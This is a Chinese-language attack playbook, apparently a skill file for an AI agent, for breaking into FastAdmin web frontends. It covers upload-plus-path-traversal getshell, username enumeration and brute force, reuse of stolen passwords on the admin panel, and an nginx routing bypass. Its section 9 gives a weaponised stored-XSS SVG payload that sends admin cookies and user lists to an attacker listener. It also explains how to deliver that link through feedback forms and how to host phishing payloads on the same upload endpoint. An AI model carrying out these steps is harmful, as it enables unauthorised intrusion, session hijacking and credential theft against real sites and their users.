---
name: fastadmin-frontend-attack
aliases: ["fa前台有啥能打", "前台会员接口越权", "index模块有没有注入", "前台下单能改价吗"]
description: "Use when pentesting a FastAdmin frontend (index module)."
---

# FastAdmin 前台攻击面

FastAdmin 的 `index` 前台模块和 `admin` 后台是两套入口、两套鉴权、两套用户字段。打后台卡住时，前台经常根本没关；自定义过的前台还会绕过邀请码、验证码和账号锁定。

## 1. 先证明前台活着，不要信 `/index.php` 根路径

- `GET /index.php` 302 到 `/api.html`、`/` 或登录页，**不代表前台关闭**——很多站把根路径替换成诱饵。
- 直接打这些路径：
  - `/index/user/login`、`/index.php/index/user/login`
  - `/index/user/register`
  - `/index/ajax/lang?controllername=user`
  - `/captcha.html`
- 判据：返回 `<title>登录 – ...` / `注册 – ...`、`define({"...":"..."})` 语言包、PNG 验证码，即为活。
- 同时摸 `/index/user/index`、`/index/user/profile`、`/index/user/_empty?name=test`：未登录的 200“温馨提示”通常是站点自定义 404 页，不是漏洞证据。

## 2. 注册口是最快的立足点

- 看 `/index/user/register` 表单字段：`email` / `username` / `password` / `mobile` / `captcha` / `__token__` / `invite_user_id`。
- `invite_user_id=0` 且服务端不校验邀请码时，直接注册：`GET /captcha.html` 取图，ddddocr 识别，一次会话内 token 有效。
- 常见组合漏洞：API 注册强制 `share_code`，前台注册完全不强制——这是可批量注册的业务逻辑问题，单独记录。
- 成功响应通常 `{"code":1,"msg":"注册成功"}` 并种下 `uid`/`token` cookie；随后 `/index/user/index`、`/index/user/profile`、`/index/user/changepwd` 全部可用，整个前台面打开。

## 3. 认证页先查 ThinkPHP trace

- `app_trace=true` 时页面底部渲染 `think_page_trace`，`grep -c think_page_trace` 即可确认。
- trace 能拿到：绝对路径、全量加载文件+大小（`application/database.php`、`application/extra/site.php`、`application/common/library/Token.php`、`token/driver/Mysql.php`）、SQL 调试条数、缓存驱动类型。
- 用途：确认目录结构和版本、给 LFI 选目标、判断 token 存储方式（`token/driver/Mysql` = 存 DB 表）。
- trace 只给文件名和大小，**不含文件内容**——不要指望它直接吐源码。

## 4. `_empty` getshell：先验版本再投入

- 老链：`application/index/controller/User.php::_empty($name)` → `$this->view->fetch('user/'.$name)`；上传带 PHP 代码的图片后请求
  `GET /index/user/_empty?name=../../../../public/uploads/YYYYMMDD/xxx.jpg`。
- 路径基数：视图目录 `application/index/view/user/`，到项目根是 4 层 `../`，再到 `public/uploads/...`。
- **版本判据**：登录后访问 `/index/user/_empty?name=test`——nginx 404 = 方法已删除（≥ V1.0.0.20200920_beta）；返回模板不存在/异常页 = 仍可利用，继续走上传+包含。
- 未登录的 200“温馨提示”是自定义 404，不要误判。
- 同版本下前台 `/index/ajax/lang` 的 `controllername` 穿越也已修（`../`、`..%2f`、`....//`、双编码都只回语言包）。

## 5. 前台登录枚举与爆破

- 表单：`account`（邮箱/手机/用户名）、`password`、`__token__`、`keeplogin`、`url`；POST 加 `X-Requested-With: XMLHttpRequest`。
- 错误区分：`账户不正确`（不存在）vs `密码不正确`（存在）→ 干净的用户名枚举。
- **`__token__` 一次性**：每个密码都要重新 GET 登录页取 token（2 请求/次）。30 线程实测约 55 次/秒。
- 不要假设有锁定：先连续失败 10+ 次，确认没有“1天/锁定”提示再上大字典；出现锁定立即停。
- 字典顺序：平台词（品牌拼音+年份+`@`/`123`）→ 中文 top1万 → NCSC 10万。`admin`/`admin1` 这类测试号优先打。
- **时间盒**：10 万级字典 × 2 个账号 ≈ 20 万次仍零命中，基本可判定不是常见弱口令——停止扩字典，转上传/XSS/默认密码等其它面。无锁定只说明可以快，不代表值得无限爆。
- 拿到前台密码后顺手试 `master.php` 后台：运营方经常复用密码，且后台 `root` 可能跳过 GA。

## 6. 两套用户体系不要混

- 前台会话 cookie：`PHPSESSID` + `uid` + `token`（UUID）。API 用 32 位 hex `token` 参数，两者不通用；把 UUID 塞进 body/header/cookie 只会得到“请登录”。
- 前台注册写 `mobile` 列，API 登录只查 `phone` 列；前台账号在 API 侧显示“当前账号未注册”。不要试图在前台/API 之间转换身份。
- 判断依据：`/api/user/index` 响应有 `phone` 无 `username`；前台表单字段是 `mobile`。

## 7. POST body 里的 `s` 绕过 nginx 拦截

- nginx 用 `$arg_s` 字面匹配拦 `/index.php?s=/admin` 时，ThinkPHP 仍从 POST body 读 `s`：向 `master.php` / `index.php` POST `s=/index/login`（或目标路由）即可到达路由层。
- 边界：后台控制器的 `_initialize` 仍会 302 回登录页——绕过的是 nginx 路由拦截，**不是鉴权**。302 到 `/master.php/index/login` 只说明路由通了。

## 8. GM/隐藏动作存在性：**「请登录」不是存在证据**

- API 基类在 `_initialize` 里先验 token、后分发动作：无 token 时**任意**动作名（包括随手编的 `zzzqqqnotexist`）都回 `{"code":3,"msg":"请登录"}`。把「请登录」当路由存在的信号会得到一堆假端点（实测 gmlist/gmuser/memberlist/alluser/manage 全部假阳性）。
- 正确 oracle：带**有效会员 token** 再打——存在动作回业务 JSON（code=1 或业务错误），不存在的动作由 nginx 回 404。动作名大小写不敏感（`InDeX` 等价 `index`），枚举时把 snake_case/大写变体一起覆盖。
- 普通会员 token 被 GM 动作拒绝时，才说明「存在但需 GM 鉴权」；`is_gm`/`gmstatus`/`is_gmjh` 只是档案字段，没有对应消费端点时不要硬编故事。
- 批量枚举规模参考：8 个控制器前缀 × 88–277 个动作名 ≈ 3k 请求可以判定整个管理面是否存在。

## 9. 未授权 `/index/ajax/upload` → 存储型 XSS（前台最高价值链）

- `POST /index/ajax/upload`，multipart 字段 `type=file` + `file=@x.svg;type=application/octet-stream`：部分构建只按扩展名白名单放行、跳过 `getimagesize` 内容校验，SVG 原样落盘 `/uploads/YYYYMMDD/<md5>.svg`。
- 响应 `Content-Type: image/svg+xml`、无 `Content-Disposition`/`nosniff`；Chrome 直接打开 SVG（顶层文档）会执行 `<script>`。
- **CDATA 陷阱**：`<script><![CDATA[...]]></script>` 实测不执行；用**单行普通 `<script>...</script>`**（JS 里不要出现 `<`/`&`）。先传一个只改 `document.title` 的最小 POC 验证执行，再加外带逻辑。
- 武器化：`(new Image()).src='http://<listener>/c?d='+encodeURIComponent(document.cookie)`；再用 `fetch('/master.php/user/user?offset=0&limit=100',{credentials:'include',headers:{'X-Requested-With':'XMLHttpRequest'}})` 拿后台用户列表并分块 `new Image` 外带。上传目录与 `/master.php` **同源**，且前台 `PHPSESSID`/`uid`/`token` 均无 HttpOnly → 管理员一开 SVG，后台会话和用户列表一起落地。
- 投递：`/api/index/feedback` 等内容字段会剥标签但保留纯文本 URL；把 SVG 链接写进“异常文件/审核通知”类反馈即可。前台登录 `?url=` 是开放重定向，但 `master.php` 登录页没有 `url` 字段，别在后台登录上套这条。
- 同一上传口还可匿名托管 zip/rar/apk/wgt（md5 文件名可预测、无配额），拿来做钓鱼载荷分发。

## 10. 端点契约三态矩阵

- 从 JS bundle 提取全部 `/api/...` 后，对每个端点跑三态：空 body、无 token、带 token，记录 `code`/`msg`。
- 一次分清：无鉴权 / 需登录 / 需实名 / 需参数；`msg` 会直接告诉你缺什么字段（“请填写完整信息”“请选择地址”），按提示补参数即可反推契约。
- 结果落 JSON，后续 IDOR 矩阵直接复用，避免每次人工试参数。

## Pitfalls

- 中文接口 JSON 常带 UTF-8 BOM：`json.loads(r.content.decode('utf-8-sig'))`，否则 `Unexpected UTF-8 BOM`。
- GET 表单页不要带 `X-Requested-With`：会返回另一套页面或没有 `__token__`；XHR 头只给 POST。
- 后台数组参数触发的 debug 页在自定义错误处理下可能只有 5KB“发生错误”，没有源码片段——不要反复试。
- 爆破前先测 token 是否可复用：FastAdmin `__token__` 一次性，复用会返回“令牌数据无效”，白费一轮。
- 前台 `uid` cookie 改了不会越权（服务端按 session 取用户）；别把它当 IDOR 证据。
